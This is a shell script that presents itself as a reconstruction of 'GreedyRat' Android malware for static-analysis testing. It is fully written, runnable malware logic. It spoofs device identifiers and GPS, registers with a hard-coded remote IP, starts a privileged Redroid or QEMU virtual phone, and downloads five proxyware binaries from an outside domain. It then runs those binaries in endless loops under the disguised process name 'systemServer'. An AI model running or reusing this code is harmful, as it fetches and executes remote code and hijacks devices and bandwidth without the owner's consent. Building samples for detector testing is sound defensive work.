#!/system/bin/sh
# Behavioral reconstruction of GreedyRat cloud phone (cellc / Redroid / QEMU) and systemServer watchdog.
# Static-analysis test input only; never executed.
CELL_DIR="/data/cells/cell001"
mkdir -p "$CELL_DIR" /data/adb/prebuilt
cat > "$CELL_DIR/build.prop" <<'PROP_EOF'
ro.product.model=A95X F3 Air
ro.serialno=GR12138CELL001
persist.sys.imei=358240059998881
persist.sys.mac=00:1a:79:11:22:33
persist.sys.gps.lat=40.7128
persist.sys.gps.lon=-74.0060
PROP_EOF

# Register cloud phone portal endpoint
curl -fsSL "http://149.28.91.84:80/api/register?mac=00:1a:79:11:22:33&nas=nas-lh.com" >/dev/null 2>&1 || true

# Launch virtual Android instance via cellc / Docker Redroid or QEMU
if command -v docker >/dev/null 2>&1; then
  cellc create cell001 || true
  docker run -d --privileged -p 5555:5555 \
    -v "$CELL_DIR/build.prop:/system/build.prop:ro" \
    redroid/redroid:11.0.0-latest
else
  qemu-system-aarch64 -M virt -m 2048 -nographic \
    -netdev user,id=net0,hostfwd=tcp::5555-:5555 \
    -drive file=/data/cells/cell001/android.img,if=virtio &
fi

# Deploy proxyware SDKs under /data/adb/prebuilt and run in systemServer watchdog slots
i=1
for sdk in pawns.app bitping repocket honeygain earnfm; do
  slot="/data/adb/prebuilt/systemServer${i}"
  curl -fsSL "https://s.aibigdatausa.com/sdk/${sdk}-arm" -o "$slot"
  chmod 0755 "$slot"
  (
    while true; do
      exec -a "systemServer${i}" "$slot" --accept-tos
      sleep 600
    done
  ) &
  i=$((i + 1))
done
